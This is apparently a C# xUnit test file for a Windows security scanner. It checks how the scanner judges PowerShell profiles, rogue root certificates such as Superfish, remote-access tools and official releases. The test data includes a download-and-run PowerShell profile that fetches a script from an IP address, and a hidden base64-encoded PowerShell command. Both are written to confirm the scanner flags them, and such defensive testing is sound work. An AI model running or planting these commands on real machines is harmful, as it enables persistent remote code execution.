using System.IO;
using System.Formats.Asn1;
using KovertShield.Core;
using KovertShield.Core.Scanning;
using KovertShield.Core.Scanning.Modules;
using KovertShield.Core.Security;
using Xunit;

namespace KovertShield.Tests;

/// <summary>PowerShell profiles, root certificates and official open-source releases.</summary>
public class CoverageTests
{
    [Fact]
    public void Prompt_tool_profiles_are_fine()
    {
        var text = "oh-my-posh init pwsh --config ~/theme.omp.json | Invoke-Expression\nInvoke-Expression (&starship init powershell)\nImport-Module $env:ChocolateyInstall\\helpers\\chocolateyProfile.psm1";
        Assert.Null(StartupModule.ProfileFinding(null, @"C:\Users\a\Documents\PowerShell\Microsoft.PowerShell_profile.ps1", false, text));
    }

    [Fact]
    public void Download_and_run_profile_is_flagged()
    {
        var text = "Invoke-WebRequest -Uri http://198.51.100.9/p.ps1 -OutFile $env:TEMP\\p.ps1\nStart-Process powershell -ArgumentList '-File', \"$env:TEMP\\p.ps1\"";
        var f = StartupModule.ProfileFinding(null, @"C:\Users\a\Documents\WindowsPowerShell\profile.ps1", false, text);
        Assert.NotNull(f);
        Assert.True(f!.Severity >= Severity.Medium);
        Assert.Contains(f.Reasons, r => r.Contains("every time PowerShell starts"));
        Assert.NotNull(f.Fix);
    }

    [Fact]
    public void Hidden_encoded_profile_is_high()
    {
        var text = "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
        var f = StartupModule.ProfileFinding(null, @"C:\Windows\System32\WindowsPowerShell\v1.0\profile.ps1", true, text);
        Assert.NotNull(f);
        Assert.Contains(f!.Reasons, r => r == "Applies to every user on this PC");
    }

    [Fact]
    public void Profile_paths_cover_both_powershells_and_all_users()
    {
        var paths = StartupModule.PowerShellProfilePaths(@"C:\Users\a\Documents").Select(p => p.Path).ToList();
        Assert.Contains(@"C:\Users\a\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1".Replace('\\', Path.DirectorySeparatorChar), paths.Select(p => p.Replace('\\', Path.DirectorySeparatorChar)));
        Assert.Contains(paths, p => p.Contains("PowerShell") && p.EndsWith("profile.ps1"));
        Assert.True(paths.Count >= 24);
    }

    private static byte[] Blob(byte[] der)
    {
        var ms = new MemoryStream();
        void Prop(uint id, byte[] data) { ms.Write(BitConverter.GetBytes(id)); ms.Write(BitConverter.GetBytes(1)); ms.Write(BitConverter.GetBytes(data.Length)); ms.Write(data); }
        Prop(3, new byte[20]);   // SHA-1 property
        Prop(32, der);           // the certificate
        Prop(11, new byte[] { 1, 2 });
        return ms.ToArray();
    }

    [Fact]
    public void Certificate_is_read_out_of_a_registry_blob()
    {
        var der = new byte[] { 0x30, 0x03, 0x02, 0x01, 0x05 };
        Assert.Equal(der, RootCertificates.CertFromBlob(Blob(der)));
        Assert.Null(RootCertificates.CertFromBlob(new byte[] { 1, 2, 3 }));
    }

    [Fact]
    public void Ctl_thumbprints_are_found_and_other_hashes_ignored()
    {
        var a = Enumerable.Range(1, 20).Select(i => (byte)i).ToArray();
        var b = Enumerable.Range(100, 20).Select(i => (byte)i).ToArray();
        var w = new AsnWriter(AsnEncodingRules.DER);
        using (w.PushSequence())                                    // ContentInfo
        {
            w.WriteObjectIdentifier("1.2.840.113549.1.7.2");
            using (w.PushSequence(new Asn1Tag(TagClass.ContextSpecific, 0, true)))
            using (w.PushSequence())                                // SignedData
            {
                w.WriteInteger(1);
                using (w.PushSetOf()) { }
                using (w.PushSequence())                            // encapContentInfo
                {
                    w.WriteObjectIdentifier("1.3.6.1.4.1.311.10.1");
                    using (w.PushSequence(new Asn1Tag(TagClass.ContextSpecific, 0, true)))
                    using (w.PushSequence())                        // CTL
                    {
                        using (w.PushSequence()) w.WriteObjectIdentifier("1.3.6.1.4.1.311.10.3.9");
                        w.WriteInteger(42);
                        w.WriteUtcTime(new DateTimeOffset(2026, 12, 1, 0, 0, 0, TimeSpan.Zero));
                        using (w.PushSequence()) w.WriteObjectIdentifier("1.3.14.3.2.26");
                        using (w.PushSequence())                    // trustedSubjects
                        {
                            using (w.PushSequence()) { w.WriteOctetString(a); using (w.PushSetOf()) { } }
                            using (w.PushSequence())
                            {
                                w.WriteOctetString(b);
                                using (w.PushSetOf())
                                using (w.PushSequence())
                                {
                                    w.WriteObjectIdentifier("1.3.6.1.4.1.311.10.11.98");
                                    using (w.PushSetOf()) w.WriteOctetString(new byte[32]); // a SHA-256 attribute, not a subject
                                }
                            }
                        }
                    }
                }
            }
        }
        var set = RootCertificates.CtlThumbprints(w.Encode());
        Assert.Equal(2, set.Count);
        Assert.Contains(Convert.ToHexString(a), set);
        Assert.Contains(Convert.ToHexString(b), set);
    }

    private static RootCertificates.RootCert Root(string subject, string thumb = "AA", int year = 2024) =>
        new(thumb, subject, subject, new DateTime(year, 1, 1), new DateTime(year + 10, 1, 1), @"HKLM\SOFTWARE\Microsoft\SystemCertificates\ROOT\Certificates\" + thumb, "this PC");

    [Fact]
    public void Roots_are_classified()
    {
        var program = new HashSet<string>(Enumerable.Range(0, 200).Select(i => "P" + i)) { "INPROGRAM" };
        var findings = RootCertificates.Check(new[]
        {
            Root("CN=DigiCert Global Root G2", "INPROGRAM"),
            Root("CN=Microsoft Root Certificate Authority, DC=microsoft, DC=com", "MS", 2001),
            Root("CN=DO_NOT_TRUST_FiddlerRoot, O=DO_NOT_TRUST, OU=Created by http://www.fiddler2.com", "FID"),
            Root("CN=Superfish, Inc.", "SF", 2014),
            Root("CN=Totally Legit Update CA", "UNK"),
            Root("CN=localhost", "LH"),
        }, program);
        Assert.DoesNotContain(findings, f => f.Key.EndsWith("inprogram") || f.Key.EndsWith(":ms"));
        Assert.Equal(Severity.Info, findings.Single(f => f.Key.EndsWith(":fid")).Severity);
        Assert.Equal(Severity.Critical, findings.Single(f => f.Key.EndsWith(":sf")).Severity);
        Assert.Equal(Severity.Medium, findings.Single(f => f.Key.EndsWith(":unk")).Severity);
        Assert.Equal(Severity.Info, findings.Single(f => f.Key.EndsWith(":lh")).Severity);
        Assert.All(findings, f => Assert.NotNull(f.Fix));
    }

    [Fact]
    public void Microsoft_named_new_root_is_not_trusted_by_name()
    {
        var program = new HashSet<string>(Enumerable.Range(0, 200).Select(i => "P" + i));
        var f = RootCertificates.Check(new[] { Root("CN=Microsoft Root Certificate Authority 2026", "FAKE", 2026) }, program);
        Assert.Single(f);
    }

    [Fact]
    public void Exact_official_release_is_not_flagged_but_known_malware_still_is()
    {
        var ev = new FileEvidence(@"C:\Users\a\Downloads\VencordInstaller.exe");
        ev.Add(new Signal(SignalKind.Unsigned, 10, "Not digitally signed"));
        ev.Add(new Signal(SignalKind.UserWritable, 8, "Located in a user-writable folder"));
        ev.Add(new Signal(SignalKind.Stealer, 30, "References Discord tokens"));
        ev.Add(new Signal(SignalKind.Injection, 20, "Can inject code"));
        var before = FileAnalyzer.Score(ev);
        ev.Add(new Signal(SignalKind.OfficialRelease, 0, "Exact official release: Vencord Installer v1.4.0"));
        var after = FileAnalyzer.Score(ev);
        Assert.True(before >= 40);
        Assert.True(after < 15);
        ev.Add(new Signal(SignalKind.KnownBad, 100, "SHA-256 matches a known malware sample"));
        Assert.Equal(100, FileAnalyzer.Score(ev));
    }
}

public class ThisPcRootTests
{
    [Fact]
    public void Root_named_after_this_pc_is_low()
    {
        var old = RootCertificates.MachineName;
        RootCertificates.MachineName = "DESKTOP-OPQ1MGB";
        try
        {
            var program = new HashSet<string>(Enumerable.Range(0, 200).Select(i => "P" + i));
            var c = new RootCertificates.RootCert("TP", "CN=desktop-opq1mgb", "CN=desktop-opq1mgb", new DateTime(2025, 1, 1), new DateTime(2035, 1, 1),
                @"HKLM\SOFTWARE\Microsoft\SystemCertificates\ROOT\Certificates\TP", "this PC");
            var f = Assert.Single(RootCertificates.Check(new[] { c }, program));
            Assert.Equal(Severity.Low, f.Severity);
        }
        finally { RootCertificates.MachineName = old; }
    }
}

[Collection("network-intel")]
public class RmmWindowsFileTests
{
    [Fact]
    public void Windows_desktop_compositor_is_not_a_remote_access_tool()
    {
        RmmIntel.AddForTest(new RmmTool("BadData", "RMM", new[] { "dwm.exe", "baddata-agent.exe" }, Array.Empty<string>()));
        try
        {
            Assert.Null(RmmIntel.ByFile("dwm.exe"));
            Assert.NotNull(RmmIntel.ByFile("baddata-agent.exe"));
            var found = HandsOnChecks.CheckRemoteAccessTools(new[]
            {
                new HandsOnChecks.RunningProgram("dwm.exe", @"C:\Windows\System32\dwm.exe"),
            });
            Assert.DoesNotContain(found, f => f.Title.Contains("BadData"));
        }
        finally { RmmIntel.ClearForTest(); }
    }
}
